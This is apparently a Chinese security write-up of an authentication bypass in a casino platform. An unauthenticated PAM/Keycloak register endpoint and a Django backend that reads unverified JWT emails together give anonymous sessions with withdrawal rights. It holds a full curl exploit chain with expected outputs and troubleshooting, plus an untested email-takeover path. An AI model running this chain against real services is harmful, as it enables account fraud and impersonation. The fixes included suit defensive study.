# PAM 匿名身份注册 → Keycloak password-grant → Django 按 JWT email 绑定并发会话

## 适用面 / 架构前提

三层结构，三者缺一不可：

1. **PAM（Player Account Management）身份网关**：形如 `api.<brand>-pam-prod.<tld>`，提供 `/identity-management/v1/*` 系列接口，背后是 Keycloak。
2. **Keycloak**：realm 与品牌同名，开启 password grant（Players 登录用）。
3. **Django/DRF 玩家端**：登录视图 `/casino/auth/login/`（另有 `/api/v1/auth/login/` 等变体）内部调用 Keycloak password grant，拿到 id_token/access_token 后交给自定义认证 backend（如 `apps/*/auth/backends.py` 的 `KeycloakBackend`），backend 里形如：

```python
class KeycloakBackend(ModelBackend):
    def authenticate(self, request, username=None, password=None, **kwargs):
        tokens = keycloak.token(username=username, password=password)  # password grant
        payload = jwt.decode(tokens["access_token"], options={"verify_signature": False})
        email = payload["email"]
        try:
            user = User.objects.get(email=email)   # ← 唯一绑定键 = email
        except User.DoesNotExist:
            user = User.objects.create(username=..., email=email, ...)
        return user
```

关键点有两处：**JWT 未验签就直接取 email**，且 **Django 用户唯一绑定键是 email**。只要上游 PAM 注册端点不鉴权，就获得了自造身份 → 直接换取生产会话的通路。

## 前置条件

- 公网可达 PAM 网关与玩家主站。
- 知道 tenant 标识（通常就是品牌名，出现在前端 bundle 的请求头 `X-Tenant-Id` 里）。
- 无需任何账号、令牌、CSRF（登录那一步才需要 csrftoken）。
- 无需具备邮箱所有权 / 收信能力（PAM 侧不发验证信或验证不影响登录）。

## 复现步骤（五发闭链，全 curl）

### 0) 定位入口

从主站前端 bundle 或浏览器网络面板中 grep：

```bash
grep -oE 'identity-management[^"'"'"']*|X-Tenant-Id[^,}]*|registrationDeviceCode' app.*.js
```

确认 PAM 基址（`api.<brand>-pam-prod.<tld>`）与 tenant 名。

### 1) 匿名注册（核心漏洞点）

```bash
curl -sS -i -X POST \
  'https://api.<brand>-pam-prod.<tld>/identity-management/v1/register' \
  -H 'Content-Type: application/json' \
  -H 'X-Tenant-Id: <tenant>' \
  -d '{
    "username":"<probe_name>",
    "email":"<probe_name>@example.org",
    "password":"<自设强口令>",
    "languageCode":"en",
    "registrationDeviceCode":"desktop",
    "consents":{"isLegalAge":true,"termsAndConditions":true}
  }'
```

**判据**：`HTTP/2 204`（空 body）即身份已在 Keycloak 建好、口令已生效。返回 400/409 时看 body：
- `email already exists` / `User exists with same email` → Keycloak email 唯一性拒绝（同邮箱第二身份不能建）。
- `tenant not found` / 401 → `X-Tenant-Id` 缺失或值不对。

### 2) 取 csrftoken

```bash
curl -sS -c jar -D headers.txt -o /dev/null 'https://<main>/casino/'
CSRF=$(grep -i 'set-cookie: csrftoken=' headers.txt | sed 's/.*csrftoken=\([^;]*\).*/\1/')
```

### 3) Keycloak password-grant → Django session

```bash
curl -sS -i -b jar -c jar -X POST 'https://<main>/casino/auth/login/' \
  -H 'Content-Type: application/json' \
  -H "X-CSRFToken: $CSRF" \
  -H 'Origin: https://<main>' \
  -H 'Referer: https://<main>/casino/' \
  -d '{"username":"<probe_name>","password":"<self-set-password>"}'
```

**判据**：

```
HTTP/2 200
{"success":true,"player_id":"<uuid>","user":{...}}
Set-Cookie: sessionid=<...>; ...
```

拿到 `player_id` + `sessionid` 即说明：Keycloak 认证通过 → Django `KeycloakBackend` 按 JWT email 找到/创建了本地 User → 会话签发成功。

### 4) 会话能力确认（只读，别做写操作）

```bash
curl -sS -b jar \
  'https://<main>/api/v1/cashier/bootstrap/?source_app=cashier'
```

**判据**：

```json
{"success":true,"data":{"config":{
  "playerId":"<uuid>",
  "userEmail":"<probe_name>@example.org",
  "username":"<probe_name>",
  "canWithdraw":true,
  "canDeposit":true,
  "kycLevel":0,
  "emailVerified":false
}}}
```

`canWithdraw=true` 且 `emailVerified=false` 是这把利用的典型指纹：**邮箱没验证也照样拿到提现资格**。

## 为什么这是 auth-bypass（而不只是"注册自由"）

1. **绕过 Django 注册端全部防护**：Django 的 `/api/v1/auth/register/` 会做一次性邮箱域过滤、CSRF 校验、邮箱验证；走 PAM 这条路这些全部跳过。
2. **匿名 → 生产会话一步到位**：不需要验证邮箱、不需要点击邮件链接、不需要任何审核。
3. **email 是 Django User 的唯一绑定键**：理论上若某 email 存在于 Django 但不存在于 Keycloak（典型场景：经 Okta/SSO 建号、从未走过 Keycloak 的员工账号或超管账号），用该入口建同 email 身份即可"冒领"该 Django 用户。
   ⚠️ **本次未在真实用户上触发**：同一 email 的第二身份会被 Keycloak 唯一性规则拒绝，所以"冒领"只在 Keycloak 侧该 email 空缺时才成立，需先确认目标 email 在 Keycloak 中不存在（可通过 `/auth/check-email` 一类 oracle 或 password grant 错误差分判断）。这一分支仅作风险记录，**没有实测证据，不要当成已验证**。

## 常见失败原因速查

| 现象 | 原因 |
|---|---|
| 注册 401 / 403 | 缺 `X-Tenant-Id`，或 tenant 名不对（从其它环境的 bundle 抄来的值可能不同） |
| 注册 400 `field required` | `registrationDeviceCode` / `languageCode` / `consents` 缺失 |
| 注册 409 / `email exists` | 该 email 在 Keycloak 已存在（唯一性），换邮箱；也意味着冒领路线在此 email 上不可用 |
| 注册 400 非法邮箱域 | PAM 侧对一次性邮箱域（mail.tm 等）有额外黑名单 |
| 登录 400 `Unable to log in with provided credentials` | 口令/用户名不一致，或注册其实没成功（回看第 1 步状态码） |
| 登录 403 CSRF | 没带 `X-CSRFToken`/`Origin`，或 jar 里的 csrftoken 与头发的不一致 |
| 登录 200 但 bootstrap 401 | cookie jar 没接上，sessionid 没带 |
| bootstrap `canWithdraw=false` | 该品牌在 cashier 层另有门槛（KYC / 首充 / 风控），属另一层问题 |

## 修复建议（判据侧）

- PAM `register` 端加认证（至少服务端会话 + 图形/行为验证码 + 邮箱验证链接）或直接关闭公网暴露。
- Django `KeycloakBackend` **必须验签** JWT（校 issuer/audience/kid），并按 `sub`（Keycloak 稳定用户 ID）而不是 `email` 绑定本地 User；email 只做展示，且 `email_verified` 必须为 true 才允许提现。
- 注册与提现资格解耦：`emailVerified=false` 时 `canWithdraw` 不得为 true。

## 合规备注

本条目记录的是对自造探针身份（未占用任何真实用户邮箱）的只读验证。到资金面（实际出款）未经授权不要推进；只读 `cashier/bootstrap` 已足够证明会话能力。
